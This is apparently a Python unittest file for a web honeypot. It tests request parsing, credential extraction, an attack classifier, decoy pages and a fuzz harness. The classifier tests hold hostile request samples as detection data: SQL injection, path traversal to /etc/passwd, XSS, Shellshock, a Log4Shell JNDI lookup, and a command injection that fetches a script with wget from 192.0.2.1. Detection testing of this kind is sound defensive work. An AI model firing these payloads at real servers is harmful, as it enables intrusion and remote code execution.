import random
import time
import unittest
from datetime import datetime, timezone

from honeypot.classifier import CATEGORIES, classify
from honeypot.decoys import choose_page, render
from honeypot.http_parser import Request, extract_credentials, head_length, parse_head
from honeypot.recorder import build_event, encode


def request(target="/", method="GET", body=b"", **headers) -> Request:
    lines = [f"{method} {target} HTTP/1.1", *(f"{k.replace('_', '-')}: {v}" for k, v in headers.items()), "", ""]
    parsed = parse_head("\r\n".join(lines).encode("latin-1"))
    return Request(**{**parsed.__dict__, "body": body})


class ParserTest(unittest.TestCase):
    def test_splits_a_normal_request(self):
        parsed = request("/a/b?x=1&y=2", Host="example.test", User_Agent="curl/8")
        self.assertEqual((parsed.method, parsed.path, parsed.query), ("GET", "/a/b", "x=1&y=2"))
        self.assertEqual(parsed.header("HOST"), "example.test")
        self.assertIsNone(parsed.problem)

    def test_marks_broken_requests(self):
        for head in (b"GET\r\n\r\n", b"GET /\r\n\r\n", b"G=T / HTTP/1.1\r\n\r\n", b"GET / FTP/1\r\n\r\n", b"\r\n\r\n"):
            with self.subTest(head):
                self.assertEqual(parse_head(head).problem, "malformed")

    def test_head_length_accepts_both_line_endings(self):
        self.assertEqual(head_length(b"GET / HTTP/1.1\r\n\r\nbody"), 18)
        self.assertEqual(head_length(b"GET / HTTP/1.1\n\nbody"), 16)
        self.assertEqual(head_length(b"GET / HTTP/1.1\r\n"), -1)

    def test_finds_credentials(self):
        cases = {
            "form": (request("/wp-login.php", "POST", b"log=admin&pwd=p%40ss"), ("admin", "p@ss")),
            "json": (request("/login", "POST", b'{"username":"root","password":12345}'), ("root", "12345")),
            "query": (request("/login?user=a&password=b"), ("a", "b")),
            "basic": (request("/manager/html", Authorization="Basic dG9tY2F0OnMzY3JldA=="), ("tomcat", "s3cret")),
            "none": (request("/"), (None, None)),
            "bad basic": (request("/", Authorization="Basic %%%"), (None, None)),
            "nested json": (request("/login", "POST", b"{" + b'"a":{' * 5000), (None, None)),
            "too many fields": (request("/login", "POST", b"a=1&" * 5000), (None, None)),
        }
        for name, (parsed, expected) in cases.items():
            with self.subTest(name):
                self.assertEqual(extract_credentials(parsed), expected)


class ClassifierTest(unittest.TestCase):
    def check(self, expected: str, samples: list[Request]):
        for sample in samples:
            with self.subTest(sample.target, body=sample.body):
                self.assertEqual(classify(sample).category, expected)

    def test_path_traversal(self):
        self.check(
            "path_traversal",
            [
                request("/../../etc/passwd"),
                request("/static/..%2f..%2f..%2fetc%2fpasswd"),
                request("/a/%252e%252e%252fconfig"),
                request("/cgi-bin/.%2e/.%2e/.%2e/x"),
                request("/view?file=..\\..\\boot.ini"),
                request("/index.php?page=/proc/self/environ"),
            ],
        )

    def test_sqli(self):
        self.check(
            "sqli",
            [
                request("/item?id=1'%20OR%20'1'='1"),
                request("/item?id=1+UNION+ALL+SELECT+NULL,NULL"),
                request("/item?id=1/**/union/**/select/**/1"),
                request("/item?id=1%20AND%201=1"),
                request("/item?id=1;SELECT+pg_sleep(5)"),
                request("/wp-login.php", "POST", b"log=admin'--&pwd=x"),
                request("/", User_Agent="x' UNION SELECT 1"),
            ],
        )

    def test_code_injection(self):
        jndi = "${" + "jndi:ldap://192.0.2.1/a}"
        self.check(
            "code_injection",
            [
                request("/ping?host=127.0.0.1;wget%20http://192.0.2.1/x.sh"),
                request("/run?cmd=a|id"),
                request("/shell?x=$(whoami)"),
                request("/index.php?-d+allow_url_include%3d1"),
                request("/", User_Agent=jndi),
                request("/", User_Agent="() { :; }; echo x"),
                request("/", User_Agent="<svg onload=alert(1)>"),
                request("/", Referer="<script>alert(1)</script>"),
                request("/search?q=<script>alert(1)</script>"),
                request("/search?q=%3Cimg%20src=x%20onerror=alert(1)%3E"),
                request("/?name={{7*7}}"),
            ],
        )

    def test_auth_attempt(self):
        self.check(
            "auth_attempt",
            [
                request("/wp-login.php", "POST", b"log=admin&pwd=123456"),
                request("/manager/html", Authorization="Basic dG9tY2F0OnRvbWNhdA=="),
                request("/xmlrpc.php", "POST", b"<methodName>wp.getUsersBlogs</methodName>"),
            ],
        )

    def test_scan(self):
        self.check(
            "scan",
            [
                request("/.env"),
                request("/.git/config"),
                request("/phpMyAdmin/index.php"),
                request("/backup.sql"),
                request("/", User_Agent="Mozilla/5.0 zgrab/0.x"),
                request("example.test:443", "CONNECT"),
                request("http://example.test/"),
                request("/", "PROPFIND"),
                Request(body=b"\x16\x03\x01", problem="not-http"),
                Request(problem="no-request"),
            ],
        )

    def test_harmless_requests_are_other(self):
        self.check(
            "other",
            [
                request("/"),
                request("/", User_Agent="Mozilla/5.0 (Linux; Android 10; id-id; Pixel) AppleWebKit/537.36"),
                request("/", Referer="https://www.example.test/search?q=how+to+select+a+union+rep&hl=ja"),
                request("/list?page=1&id=2&sort=name"),
                request("/theme", "POST", b'{"color":"#ffffff","title":"cats and dogs"}'),
                request("/article?title=it's+here"),
                request("/favicon.ico"),
            ],
        )

    def test_hostile_strings_stay_fast(self):
        shapes = ("'" * 9000, "${" * 4500, "../" * 3000, "union " * 1500, "a or 1" * 1500, "{{" * 4500, "%25" * 3000)
        for text in shapes:
            started = time.perf_counter()
            classify(request("/?q=" + text.replace(" ", "+"), "POST", text.encode(), User_Agent=text))
            with self.subTest(text[:6]):
                self.assertLess(time.perf_counter() - started, 0.5)


class DecoyTest(unittest.TestCase):
    def test_input_never_appears_in_a_response(self):
        marker = "zq7marker"
        paths = ["/", "/wp-login.php", "/admin", "/phpmyadmin", "/.env", "/xmlrpc.php", f"/{marker}", "/.git/config"]
        for path in paths:
            for method in ("GET", "POST", "HEAD", "PUT", marker.upper()):
                sample = request(f"{path}?{marker}=1", method, f"log={marker}&pwd={marker}".encode(), Host=marker)
                with self.subTest(path, method=method):
                    self.assertNotIn(marker.encode(), render(choose_page(sample)).lower())

    def test_login_always_fails(self):
        for path in ("/wp-login.php", "/admin", "/phpmyadmin", "/manager/html", "/xmlrpc.php"):
            answer = render(choose_page(request(path, "POST", b"log=admin&pwd=admin")))
            with self.subTest(path):
                self.assertRegex(answer.lower(), rb"incorrect|invalid|cannot log in|unauthorized")
                self.assertNotIn(b"set-cookie", answer.lower())

    def test_requested_decoys_exist(self):
        for path in ("/wp-login.php", "/admin", "/.env", "/phpmyadmin", "/phpMyAdmin/", "//wp-login.php"):
            with self.subTest(path):
                self.assertEqual(choose_page(request(path)).status, 200)
        self.assertEqual(choose_page(request("/no-such-page")).status, 404)


class FuzzTest(unittest.TestCase):
    def test_random_input_never_raises(self):
        rng = random.Random(20261231)
        pieces = [b"GET ", b"POST ", b"/", b"?", b"%", b"%2e", b"../", b"\r\n", b"\n\n", b":", b"HTTP/1.1", b"Host",
                  b"Authorization: Basic ", b"\x00", b"\xff\xfe", b"\xe2\x80\xae", b"{", b'"', b"&", b"=", b"1" * 5000]  # fmt: skip
        moment = datetime(2026, 12, 31, tzinfo=timezone.utc)
        for _ in range(3000):
            raw = b"".join(rng.choice(pieces) if rng.random() < 0.7 else rng.randbytes(6) for _ in range(rng.randint(1, 25)))
            sample = Request(**{**parse_head(raw).__dict__, "body": raw})
            event = build_event(sample, ip="192.0.2.1", port=1, status=200, sensor="test", moment=moment, sequence=1)
            line = encode(event)
            self.assertIn(event["category"], CATEGORIES)
            self.assertEqual(line.count(b"\n"), 1)
            self.assertTrue(all(32 <= byte < 127 for byte in line[:-1]))
            choose_page(sample)


if __name__ == "__main__":
    unittest.main()
